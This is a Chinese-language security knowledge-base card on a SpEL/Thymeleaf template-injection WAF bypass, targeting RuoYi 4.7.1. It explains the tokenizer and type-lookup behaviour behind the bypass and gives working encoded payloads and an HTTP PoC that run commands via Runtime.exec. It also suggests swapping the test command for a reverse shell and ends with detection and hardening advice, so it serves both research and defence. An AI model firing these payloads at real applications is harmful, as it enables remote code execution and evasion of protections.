---
id: web-java-expression-spel-tokenizer-control-char-javalang-short-name-waf-bypass
title: SpEL 表达式 WAF 绕过：Tokenizer 会跳过 \u0000/\r/\n/\t/空格，可在 token 间插控制字符并利用 java.lang 默认前缀写短类名 Runtime
type: scenario
domain: web
path: web/java/expression/spel
technique: spel-tokenizer-control-char-javalang-default-prefix-waf-bypass
aliases:
- SpEL WAF 绕过
- Thymeleaf SSTI 绕 WAF
- 玄某盾绕过
- SpEL 控制字符绕过
- T(Runtime) 短类名
- java.lang 默认前缀
tags:
- spel
- thymeleaf
- ssti
- waf-bypass
- control-char
- java
- ruoyi
- expression-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V816
  verified_at: '2026-11-15T12:23:32+08:00'
  notes: 已对照原文全文与本地19张图片核对：WAF 拦截页、SPELVariableExpressionEvaluator getExpression/evaluate、InternalSpelExpressionParser doParseExpression、Tokenizer 构造追加 \0 结束标记、process 对 \u0000/\r/\n/\t/空格跳过、%00/%0D/%0A/%09 编码、ThymeleafEvaluationContext 继承 StandardEvaluationContext、StandardTypeLocator.registerImport(java.lang) 与 findType 前缀重试、长/短类名 payload 均成功弹计算器，全部与卡一致。dedup 推荐 new（与既有 RuoYi/Thymeleaf-3.0.12 内部检查绕过卡为不同触发环境与技术，append_scenario 成立）。原文仅给 RuoYi 4.7.1 目标与本地 SB2.7.1/JDK8 环境，未设 affected_versions；未执行原文命令。
---

## 一句话结论

当 WAF 按 `T(java.lang.Runtime).getRuntime().exec(` 这类字符串特征拦截 SpEL/Thymeleaf SSTI 时，利用 SpEL `Tokenizer` 把 `\u0000`、`\r`、`\n`、`\t` 和空格当空白跳过（不构成 token 的一部分）的特性，在 token 边界插入这些控制字符仍能被正常解析；同时 `StandardTypeLocator` 默认把 `java.lang` 注册为已知包前缀，`T(Runtime)` 等价于 `T(java.lang.Runtime)`，最终 payload `__${T%20(%0aRuntime%09).%0dgetRuntime%0a(%09)%0d.%00exec('calc')}__::.x` 可绕过玄某盾并执行命令。

## 原理

- **SpEL 词法解析跳过空白**：`InternalSpelExpressionParser#doParseExpression` 使用 `Tokenizer`，`Tokenizer` 构造时在表达式末尾追加一个 `\u0000`（NUL）作为结束标记（源码为 `(inputData + "\0").toCharArray()`）；`process()` 按字符遍历，遇到 `a-z/A-Z` 走 `lexIdentifier`（继续吃掉 `a-z A-Z 0-9 _ $` 组成标识符），否则进入 switch——遇到 `\u0000`、`\r`、`\n`、`\t` 与空格时不做任何处理、直接跳到下一字符。也就是说这些字符可以出现在任意两个 token 之间而不影响语法。
- **token 边界可插控制字符**：`T (java.lang.Runtime).getRuntime().exec('calc')` 中可把空白换成 `%0a/%09/%0d/%00`，写成 `T%20(%0ajava.lang.Runtime%09).%0dgetRuntime%0a(%09)%0d.%00exec('calc')`，SpEL 解析结果不变，但任何按原始字符串匹配 `Runtime).getRuntime().exec`、`java.lang.Runtime` 的 WAF 规则都失配。
- **java.lang 默认前缀**：`T` 对应 `TypeReference#getValueInternal`，通过 `ExpressionState#findType` 调用 `EvaluationContext#getTypeLocator`；Thymeleaf 的 `ThymeleafEvaluationContext` 继承 `StandardEvaluationContext`，默认使用 `StandardTypeLocator`。其构造方法会 `registerImport("java.lang")`，把 `java.lang` 放进 `knownPackagePrefixes`；`findType` 先按原样找类，找不到时依次拼接已知前缀再找。因此 `T(Runtime)` 能直接解析到 `java.lang.Runtime`，payload 里不再需要出现 `java.lang`。
- **Thymeleaf SSTI 上下文**：RuoYi 等 Spring 应用把 `fragment` 拼进视图名 `prefix + "/cache::" + fragment`，`__${...}__` 预处理会先求值内部 SpEL；`__${...}__::.x` 是片段选择器形式。底层仍是 SpEL 注入，因此上述词法层绕过对直接 SpEL 注入同样适用。
- **为什么 WAF 失效**：WAF 通常对参数做 URL 解码后按正则/关键字匹配，未把 `\u0000 \r \n \t` 视为可忽略空白（或匹配前未规范化）；而 SpEL 在词法阶段主动跳过它们，形成解析差异（parser differential）。

## 触发条件

- 存在 SpEL 求值点：Thymeleaf 片段/视图名 `__${...}__` 预处理、模板表达式，或应用直接把参数交给 `SpelExpressionParser`。
- 原文目标为 RuoYi 4.7.1（`/monitor/cache/getNames` 等 fragment 入口），本地验证环境为 Spring Boot 2.7.1 + JDK8；测试接口 `GET /index?s=` 直接把 `s` 送入 `SpelExpressionParser#parseExpression` 求值。
- WAF 对 `T(java.lang.Runtime)`、`getRuntime().exec`、`Runtime` 等做字符级特征匹配，且不先剥离/归一化控制字符。
- 目标使用 Spring/Thymeleaf 且未禁用片段表达式、未使用 `SimpleEvaluationContext` 等限制上下文。
- 命令执行需要 SpEL 上下文允许静态类型引用与方法调用（`StandardEvaluationContext` 默认允许）。

## 利用步骤

1. 先发朴素 payload 确认拦截：`fragment=__${T(java.lang.Runtime).getRuntime().exec('calc')}__::.x` 或 `fragment=${T(java.lang.Runtime).getRuntime().exec('calc')}`；玄某盾会拦截 `${}` 与完整类名特征。
2. 在 token 边界插入控制字符，构造 `T%20(%0ajava.lang.Runtime%09).%0dgetRuntime%0a(%09)%0d.%00exec('calc')`，本地 Spring Boot 测试环境验证弹计算器。
3. 利用 `java.lang` 默认前缀缩短类名：`T%20(%0aRuntime%09).%0dgetRuntime%0a(%09)%0d.%00exec('calc')`，同样生效并进一步避开 `java.lang` 特征。
4. 组合成最终 Thymeleaf payload：`__${T%20(%0aRuntime%09).%0dgetRuntime%0a(%09)%0d.%00exec('calc')}__::.x`，URL 编码后提交到存在 SSTI 的 `fragment`/`s` 参数。
5. 将 `calc` 替换为反弹 shell/写文件命令；若命令中含空格或引号，同样可用控制字符或 `String` 拼接变形。

## PoC

```http
GET /index?s=T%20(%0aRuntime%09).%0dgetRuntime%0a(%09)%0d.%00exec(%27calc%27) HTTP/1.1
Host: localhost:9898
```

```text
# Thymeleaf SSIT 最终 payload（fragment 参数，URL 编码后提交）
__${T%20(%0aRuntime%09).%0dgetRuntime%0a(%09)%0d.%00exec('calc')}__::.x
```

```text
# 原始被拦截 payload 的演变
T%20(java.lang.Runtime).getRuntime().exec('calc')
-> T%20(%0ajava.lang.Runtime%09).%0dgetRuntime%0a(%09)%0d.%00exec('calc')
-> T%20(%0aRuntime%09).%0dgetRuntime%0a(%09)%0d.%00exec('calc')
```

## 变体与关联

- 变体：`\u0000`、`\r`、`\n`、`\t`、空格五种字符可互换/组合，插在 `T` 与 `(`、类名与方法名之间、`)` 与 `.` 之间、方法名与 `(` 之间均可。
- 变体：`T(Runtime)` 依赖 `StandardTypeLocator` 的 `java.lang` 默认前缀；若目标自定义 TypeLocator 或使用 `SimpleEvaluationContext`，短类名与静态访问都会失效。
- 关联：[[web-java-expression-spel-ruoyi-471-thymeleaf-cache-demoform-fragment-ssti]] 是同一 RuoYi 4.7.1 fragment sink 与 Thymeleaf 3.0.12 内部检查的 T 空白绕过；本卡侧重外部 WAF 特征绕过（多位置控制字符 + java.lang 短类名），PoC 与触发环境不同，按 append_scenario 新增。
- 关联：[[web-java-expression-spel-thymeleaf-312-typestatic-whitespace-bypass]]（受限上下文 `T (` 检测绕过）、[[web-java-expression-spel-injection-to-rce]]（SpEL 注入基础）。
- 边界：WAF 若在匹配前把参数按空白/控制字符归一化，或禁用 `%00`、对 `__${` 做拦截，本绕过失效；Thymeleaf 新版本与 `SimpleEvaluationContext` 也会限制。

## 检测与防御

- 检测：请求参数（`fragment`、`s` 等）出现 `%00`、`%0d`、`%0a`、`%09` 与 `T`、`Runtime`、`exec`、`__${` 的组合；同一参数解码后含非常规空白分布。
- 修复：WAF/校验前先对输入做规范化（剥离 `\u0000`/控制字符、统一空白、多次 URL 解码），再匹配表达式特征；应用侧禁用 Thymeleaf 片段表达式中的预处理或对 `fragment` 做白名单，使用 `SimpleEvaluationContext` 限制类型引用与方法调用。
- 加固：升级 Thymeleaf/Spring 至安全版本；SSTI 入口参数不允许包含 `${`、`#{`、`__${`；对命令执行类关键字的组合检测仅作补充。
